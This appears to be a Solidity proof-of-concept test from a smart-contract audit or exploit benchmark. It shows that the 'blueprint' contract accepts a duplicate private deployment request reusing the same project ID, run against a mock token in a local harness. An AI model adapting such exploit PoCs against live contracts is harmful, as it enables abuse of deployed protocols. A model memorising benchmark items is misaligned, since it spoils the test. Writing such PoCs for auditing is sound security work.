// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L07_r1 is ExhibitHarness {
    address constant USER = address(0xB0B);
    address constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    bytes32 constant PID = bytes32(uint256(0x1234));

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(USER, 1000e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createPrivate(bytes32 pid, string memory prop, string memory url)
        private
        returns (bool ok)
    {
        vm.prank(USER);
        (ok, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndPrivateDeploymentRequest(bytes32,string,address,string)",
                pid, prop, WORKER, url
            )
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();
        _attacker(USER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        string memory prop = "base64Proposal";
        bool ok1 = _createPrivate(PID, prop, "https://a.example");
        assertTrue(ok1, "first private deployment request failed");

        bool ok2 = _createPrivate(PID, prop, "https://b.example");
        assertTrue(ok2, "duplicate private deployment request should succeed");
    }
}
